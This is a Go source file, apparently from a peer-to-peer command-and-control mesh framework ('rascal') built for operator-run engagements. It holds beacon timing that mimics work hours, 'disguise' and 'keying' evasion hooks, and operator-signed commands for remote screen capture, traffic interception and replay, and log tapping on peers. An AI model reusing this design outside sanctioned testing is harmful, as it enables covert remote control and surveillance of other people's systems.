						// takes the profile's timing verbatim — a reload is an explicit
						// re-read of the file, not a CLI override — and UpdateTiming
						// re-applies the framework defaults for any field left zero.
						pollClient.UpdateTiming(polling.TimingConfig{
							MinInterval:  time.Duration(prof.Network.PollMinMs) * time.Millisecond,
							MaxInterval:  time.Duration(prof.Network.PollMaxMs) * time.Millisecond,
							JitterPct:    prof.Network.PollJitterPct,
							JitterSigma:  prof.Network.JitterSigma,
							JitterMaxMul: prof.Network.JitterMaxMul,
							Burst:        prof.Network.JitterBurst,
							Schedule: polling.HumanSchedule{
								WorkStart:  prof.Network.WorkHoursStart,
								WorkEnd:    prof.Network.WorkHoursEnd,
								SleepStart: prof.Network.SleepStart,
								SleepEnd:   prof.Network.SleepEnd,
							},
						})
					}
					if ar := prof.Disguise.Apply(); len(ar.Applied) > 0 {
						logger.Debug("profile hot-reload: disguise re-applied: %s", strings.Join(ar.Applied, ", "))
					}
					if kr := prof.Keying.Evaluate(); !kr.OK {
						logger.Debug("profile hot-reload: keying gate now unsatisfied (%s) — live session left running", kr.Reason)
					}
					logger.Debug("profile hot-reloaded from %s", *profilePath)
				}
			}
		})
		logger.Debug("profile hot-reload armed (%s)", *profilePath)
	}

	logger.Info("Node started: %s", n.ID().String())
	logger.Debug("Listening on: %s", n.Addrs())

	// Wait for shutdown
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)
	<-sigCh

	// Graceful bridge handoff (Sprint 1.4): tell survivors about our neighbours
	// before we tear anything down, so the mesh cross-connects instead of
	// silently splitting where we sat. Bounded so shutdown stays prompt.
	if resGossip != nil {
		resGossip.AnnounceDeparture(750 * time.Millisecond)
	}

	if ttlWatcher != nil {
		ttlWatcher.Stop()
	}
	if pollClient != nil {
		pollClient.Stop()
	}
	if lotsBeacon != nil {
		lotsBeacon.Stop()
	}
	if server != nil {
		server.Stop()
	}
	if bootDisc != nil {
		bootDisc.Stop()
	}
	if dhtDisc != nil {
		dhtDisc.Stop()
	}
	if mdnsDisc != nil {
		mdnsDisc.Stop()
	}
}

// validateOperatorKey checks a candidate operator private key against the
// operator public key(s) baked into this build. It returns "" when the key is
// acceptable (or when the key can't be validated because no public key is baked
// — a fail-closed build, which is surfaced elsewhere), or an "error: ..." string
// to return verbatim to the caller when the key is malformed or does not match.
//
// This closes a silent footgun: SetPrivateKey stores any bytes, so signing in
// with a stale/rotated/wrong key used to return "signed" while every peer then
// dropped the resulting commands as "unsigned/invalid" — a false success. We
// reject the mismatch up front so the operator learns immediately.
func validateOperatorKey(privB64 string) string {
	if !signing.Configured() {
		// No baked trust anchor: we cannot verify the key here, and the rascal
		// already runs fail-closed. Allow it (nothing to check against) rather
		// than block; the keyless-build warning is emitted at startup.
		return ""
	}
	ok, err := signing.PrivateKeyMatchesConfigured(privB64)
	if err != nil {
		return "error: " + err.Error()
	}
	if !ok {
		return "error: private key does not match this build's operator public key " +
			"(wrong or rotated key?) — commands signed with it would be rejected by every peer"
	}
	return ""
}

func handleCommand(cmd string, args []string, n *node.Node, proto *protocol.Protocol, _ *ipc.RascalServer) string {
	switch cmd {
	case "id":
		return n.ID().String()

	case "peers":
		return n.ListPeers()

	case "peerlist":
		// Return JSON list of peer IDs for tab completion
		peers := n.PeerManager().List()
		ids := make([]string, len(peers))
		for i, p := range peers {
			ids[i] = p.String()
		}
		data, _ := json.Marshal(ids)
		return string(data)

	case "radar":
		// SINGLE-FLIGHT: a caller that arrives while a sweep is running waits
		// for it instead of starting a second. See rascal/singleflight.go for
		// why the single global result slot makes that mandatory.
		return radarFlight.Do(func() string { return collectRadar(args, proto) })
	case "topology":
		// SINGLE-FLIGHT, same reason: one broadcast and one three-second
		// window serve the whole burst a page load produces.
		return topoFlight.Do(func() string { return collectTopology(n, proto) })
	case "info":
		info, err := command.NewInfoCommand().Execute(context.Background(), "")
		if err != nil {
			return redactErr(err)
		}
		return info

	case "env":
		env, err := command.NewEnvCommand().Execute(context.Background(), "")
		if err != nil {
			return redactErr(err)
		}
		return env

	case "sign":
		if len(args) < 1 {
			return "usage: sign <private_key_base64>"
		}
		if msg := validateOperatorKey(args[0]); msg != "" {
			return msg
		}
		proto.SetPrivateKey(args[0])
		return "signed"

	case "auth-status":
		if proto.HasPrivateKey() {
			return "signed"
		}
		return "unsigned"

	case "chat-poll":
		// Return the current operator-chat log + presence roster as JSON for the
		// web UI / controller to render. Read-only; works whether or not signed in.
		if opChat == nil {
			return `{"topic":"","signed":false,"messages":[],"roster":[]}`
		}
		data, err := json.Marshal(opChat.Snapshot())
		if err != nil {
			return "error: " + err.Error()
		}
		return string(data)

	case "op-name":
		// Return this daemon's operator display handle for attribution. When the
		// signed-in operator key's KID has a registered label (M1), that KEY-BOUND
		// label is returned; otherwise the free-form --op-name flag (or a short node
		// id when blank). Read-only; the controller caches it at startup to attribute
		// notes and audit-log entries. Never a secret.
		if opChat == nil {
			return ""
		}
		name, _ := opChat.ResolvedName()
		return name

	case "set-op-name":
		// Change this daemon's operator display handle at runtime (the `operator
		// name` controller command). Beacons the new handle to the presence roster
		// immediately. Returns the RESOLVED handle: for a key-bound (verified) label
		// (M1) the baked label wins, so the reply may differ from the requested
		// handle — the controller surfaces that. Never a secret.
		if opChat == nil {
			return "error: operator chat unavailable"
		}
		if len(args) < 1 {
			return "usage: set-op-name <handle>"
		}
		resolved, verified, err := opChat.SetName(strings.Join(args, " "))
		if err != nil {
			return "error: " + err.Error()
		}
		if verified {
			// Signal the key-bound override so the controller can warn that the
			// mesh-visible handle stays the verified label.
			return "verified:" + resolved
		}
		return resolved

	case "chat-send":
		// Post a message to the operator chat. Gated on being a signed-in operator
		// (pkg/opchat also signs with the operator key and peers verify it).
		if opChat == nil {
			return "error: operator chat unavailable"
		}
		if len(args) < 1 {
			return "usage: chat-send <message>"
		}
		if err := opChat.SendChat(strings.Join(args, " ")); err != nil {
			return "error: " + err.Error()
		}
		return "sent"

	case "eng-set-head":
		// Push the controller's active engagement identity into the sync plane. The
		// arg is a JSON object {name,status,operator,scope[]}; an empty/"" name clears
		// the local head. engsync owns owner/version. Never carries secrets or keys.
		if engSync == nil {
			return "error: engagement sync unavailable"
		}
		if len(args) < 1 {
			return "usage: eng-set-head <json>"
		}
		var in struct {
			Name     string   `json:"name"`
			Status   string   `json:"status"`
			Operator string   `json:"operator"`
			Scope    []string `json:"scope"`
		}
		if err := json.Unmarshal([]byte(strings.Join(args, " ")), &in); err != nil {
			return "error: " + err.Error()
		}
		engSync.SetLocal(in.Name, in.Status, in.Operator, in.Scope)
		return "ok"

	case "eng-adopt":
		// Adopt a peer operator's engagement head verbatim (same name/owner/version)
		// so this operator joins their engagement instead of running a parallel one —
		// the path to the shared "fixed" state. Returns the adopted head as JSON so
		// the controller can materialise the engagement locally.
		if engSync == nil {
			return "error: engagement sync unavailable"
		}
		if len(args) < 1 {
			return "usage: eng-adopt <engagement-name>"
		}
		head, ok := engSync.Adopt(args[0])
		if !ok {
			return "error: no peer engagement head named " + args[0]
		}
		data, err := json.Marshal(head)
		if err != nil {
			return "error: " + err.Error()
		}
		return string(data)

	case "eng-sync-status":
		// Return the engagement-sync view (local head + per-operator classification)
		// as JSON for the controller / web UI. Read-only.
		if engSync == nil {
			return `{"signed_in":false,"has_local":false,"peers":[]}`
		}
		data, err := json.Marshal(engSync.SnapshotStatus())
		if err != nil {
			return "error: " + err.Error()
		}
		return string(data)

	case "sign-file":
		if len(args) < 1 {
			return "usage: sign-file <path_to_key_file>"
		}
		keyData, err := os.ReadFile(args[0])
		if err != nil {
			return "error reading key file: " + err.Error()
		}
		key := strings.TrimSpace(string(keyData))
		if key == "" {
			return "error: key file is empty"
		}
		if msg := validateOperatorKey(key); msg != "" {
			return msg
		}
		proto.SetPrivateKey(key)
		return "signed"

	case "send":
		if len(args) < 2 {
			return "usage: send <nodeID> <command>"
		}
		if !proto.HasPrivateKey() {
			return "error: not signed in. Use 'sign <private_key>' first"
		}
		return proto.SendCommand(args[0], strings.Join(args[1:], " "))

	case "rotate-psk":
		// Live-rotate the mesh wire-encryption key: broadcast an operator-signed,
		// PSK-sealed notice and rotate our own envelope. Application-layer only —
		// pnet/topic/DHT identifiers stay fixed (documented rest-gap). The new PSK
		// is generated here (never typed on the wire) and returned for display.
		if !proto.HasPrivateKey() {
			return "error: not signed in. Use 'sign <private_key>' first"
		}
		grace := 60 * time.Second
		if len(args) > 0 {
			d, err := time.ParseDuration(args[0])
			if err != nil {
				return "error: invalid grace duration (e.g. 60s, 2m): " + err.Error()
			}
			grace = d
		}
		newPSK, err := proto.RotateMeshPSK(grace)
		if err != nil {
			return "error: " + err.Error()
		}
		return "rotated\t" + newPSK + "\t" + grace.String()

	case "screen":
		if len(args) < 1 {
			return "usage: screen <peerID>"
		}
		peerID := args[0]
		go proto.SendCommand(peerID, "screen")
		return "screen-" + peerID

	case "screen-stop":
		if len(args) < 1 {
			return "usage: screen-stop <peerID>"
		}
		go proto.SendCommand(args[0], "screen-stop")
		return "ok"

	case "intercept":
		// Forward a fully-built "intercept …" peer command to the target and return
		// the stream cmdID the controller subscribes to (parallels the screen verb).
		// args[0]=peer, args[1]=the peer command line (e.g. "intercept start …").
		if len(args) < 2 {
			return "usage: intercept <peerID> <intercept-command>"
		}
		peerID := args[0]
		go proto.SendCommand(peerID, args[1])
		return command.InterceptCmdIDPrefix + peerID

	case "intercept-rules":
		// Write an opaque RULES frame (produced by the controller-side viewer) back
		// down onto the target's still-open capture stream.
		if len(args) < 2 {
			return "usage: intercept-rules <peerID> <base64>"
		}
		if interceptRelay == nil {
			return "error: intercept relay not active"
		}
		data, err := base64.StdEncoding.DecodeString(args[1])
		if err != nil {
			return "error: decode rules: " + err.Error()
		}
		if err := interceptRelay.WriteRules(args[0], data); err != nil {
			return "error: " + err.Error()
		}
		return "ok"

	case "intercept-resolve":
		// Write an opaque RESOLVE frame (an interactive hold/forward decision
		// produced by the controller-side viewer) back down onto the target's
		// still-open capture stream. Same relay as intercept-rules; the frame
		// type byte tells the on-target I/O thread it is a hold decision.
		if len(args) < 2 {
			return "usage: intercept-resolve <peerID> <base64>"
		}
		if interceptRelay == nil {
			return "error: intercept relay not active"
		}
		data, err := base64.StdEncoding.DecodeString(args[1])
		if err != nil {
			return "error: decode resolve: " + err.Error()
		}
		if err := interceptRelay.WriteResolve(args[0], data); err != nil {
			return "error: " + err.Error()
		}
		return "ok"

	case "intercept-replay":
		// Write an opaque REPLAY frame (a Repeater send produced by the
		// controller-side viewer) back down onto the target's still-open capture
		// stream. Same relay as intercept-rules/-resolve; the frame type byte tells
		// the far end it is a replay. Only a forward-proxy agent acts on it, and it
		// re-validates the target host against its scope guard before dialing.
		if len(args) < 2 {
			return "usage: intercept-replay <peerID> <base64>"
		}
		if interceptRelay == nil {
			return "error: intercept relay not active"
		}
		data, err := base64.StdEncoding.DecodeString(args[1])
		if err != nil {
			return "error: decode replay: " + err.Error()
		}
		if err := interceptRelay.WriteReplay(args[0], data); err != nil {
			return "error: " + err.Error()
		}
		return "ok"

	case "intercept-stop":
		if len(args) < 1 {
			return "usage: intercept-stop <peerID>"
		}
		go proto.SendCommand(args[0], "intercept stop")
		return "ok"

	case "logtap":
		// Forward a fully-built "logtap …" peer command to the target and return the
		// stream cmdID the controller subscribes to (parallels the intercept verb).
		// args[0]=peer, args[1]=the peer command line (e.g. "logtap start uls …").
		if len(args) < 2 {
			return "usage: logtap <peerID> <logtap-command>"
		}
		peerID := args[0]
		go proto.SendCommand(peerID, args[1])
		return command.LogtapCmdIDPrefix + peerID

	case "logtap-stop":
		if len(args) < 1 {
			return "usage: logtap-stop <peerID>"
		}
		go proto.SendCommand(args[0], "logtap stop")
		return "ok"

	case "connect":
		if len(args) < 1 {
			return "usage: connect <multiaddr>"
		}
		addr := strings.Join(args, "")
		ctx, cancel := context.WithTimeout(n.Context(), 15*time.Second)
		defer cancel()
		if err := n.Connect(ctx, addr); err != nil {
			return redactErr(err)
		}
		return "connected"

	case "addrs":
		addrs := n.FullAddrs()
		data, _ := json.Marshal(addrs)
		return string(data)

	case "known-peers":
		peers := n.KnownPeerAddrs()
		data, _ := json.Marshal(peers)
		return string(data)

	case "quit":
		return "goodbye"

	default:
		return fmt.Sprintf("unknown command: %s", cmd)
	}
}

// collectRadar runs one radar sweep. Extracted from handleCommand so the
// single-flight wrapper has something to call; the body is unchanged.
func collectRadar(args []string, proto *protocol.Protocol) string {
	// Broadcast ping and collect responses
	radarMu.Lock()
	radarResults = make(map[string]RadarResult)
	radarActive = true
	radarStart = time.Now()
	radarMu.Unlock()

	// Send radar ping
	pingID := protocol.NewCorrelationID()
	proto.Broadcast(pingID)

	// Wait for responses (configurable timeout)
	timeout := 3 * time.Second
	if len(args) > 0 {
		if d, err := time.ParseDuration(args[0]); err == nil {
			timeout = d
		}
	}
	time.Sleep(timeout)

	// Collect results
	radarMu.Lock()
	radarActive = false
	results := make([]RadarResult, 0, len(radarResults))
	for _, r := range radarResults {
		results = append(results, r)
	}
	radarMu.Unlock()

	// Return JSON results
	data, _ := json.Marshal(results)
	return string(data)

}

// collectTopology runs one topology collection. Extracted from handleCommand
// so the single-flight wrapper has something to call; the body is unchanged.
func collectTopology(n *node.Node, proto *protocol.Protocol) string {
	// Broadcast topology request and collect peer lists
	topoMu.Lock()
	topoGraph = make(map[string][]string)
	topoActive = true
	topoMu.Unlock()

	// Add our own peer list
	myPeers := n.PeerManager().List()
	myPeerIDs := make([]string, len(myPeers))
	for i, p := range myPeers {
		myPeerIDs[i] = p.String()
	}
	topoMu.Lock()
	topoGraph[n.ID().String()] = myPeerIDs
	topoMu.Unlock()

	// Request topology from all nodes
	reqID := protocol.NewCorrelationID()
	proto.BroadcastTopology(reqID)

	// Wait for responses
	time.Sleep(3 * time.Second)

	// Build graph
	topoMu.Lock()
	topoActive = false

	nodeSet := make(map[string]bool)
	edges := []TopoEdge{}
	edgeSet := make(map[string]bool)

	for nodeID, peers := range topoGraph {
		nodeSet[nodeID] = true
		for _, peer := range peers {
			nodeSet[peer] = true
			// Create sorted edge key to avoid duplicates
			edgeKey := nodeID + "-" + peer
			if peer < nodeID {
				edgeKey = peer + "-" + nodeID
			}
			if !edgeSet[edgeKey] {
				edgeSet[edgeKey] = true
				edges = append(edges, TopoEdge{Source: nodeID, Target: peer})
			}
		}
	}

	// Get peer connection information for IP/CIDR extraction
	peerAddrs := n.GetPeerConnections()

	// Create nodes with IP and CIDR information
	selfID := n.ID().String()
	nodes := make([]TopoNode, 0, len(nodeSet))
	for nodeID := range nodeSet {
		// Named tn, not node: the pkg/node import owns that identifier
		// here and IsOverlayAddr is reached through it.
		tn := TopoNode{ID: nodeID}
		if nodeID == selfID {
			tn.IsSelf = true
		}

		// Extract IP from available multiaddrs. An overlay peer has no IP
		// to extract — its address component carries a KEY — so it is
		// reported as overlay and grouped under its own hull instead of
		// silently joining the unlabelled "default" one together with
		// every peer whose address merely failed to parse.
		//
		// OVERLAY MEANS "REACHED ONLY OVER THE OVERLAY", and that is a
		// decision rather than a detail. A bridge (-transport ovl+tcp)
		// holds both kinds of address at once; it is marked as a plain
		// rascal, because an IP path to it exists and that is how this
		// console reaches it. The flag answers the question an operator
		// actually has — "is there a route to this peer that does not go
		// through the overlay?" — and a bridge's answer is yes.
		//
		// Measured: the loop used to break on the first address that
		// yielded an IP, so whether a bridge came out as overlay depended
		// on the ORDER host.Addrs() happened to return. Every address is
		// now scanned and the rule applied afterwards.
		if addrs, exists := peerAddrs[nodeID]; exists && len(addrs) > 0 {
			tn.IP, tn.Overlay = topoClassify(addrs)
			switch {
			case tn.Overlay:
				tn.CIDRRange = topoOverlayGroup
			case tn.IP != "":
				tn.CIDRRange = calculateCIDRRange(tn.IP)
				tn.HasInternet = hasInternetAccessFromIP(tn.IP)
			}
		}

		nodes = append(nodes, tn)
	}

	// Generate clusters based on CIDR ranges
	clusters := groupNodesByCIDR(nodes)

	graph := TopoGraph{Nodes: nodes, Edges: edges, Clusters: clusters}
	topoMu.Unlock()

	data, _ := json.Marshal(graph)
	return string(data)

}
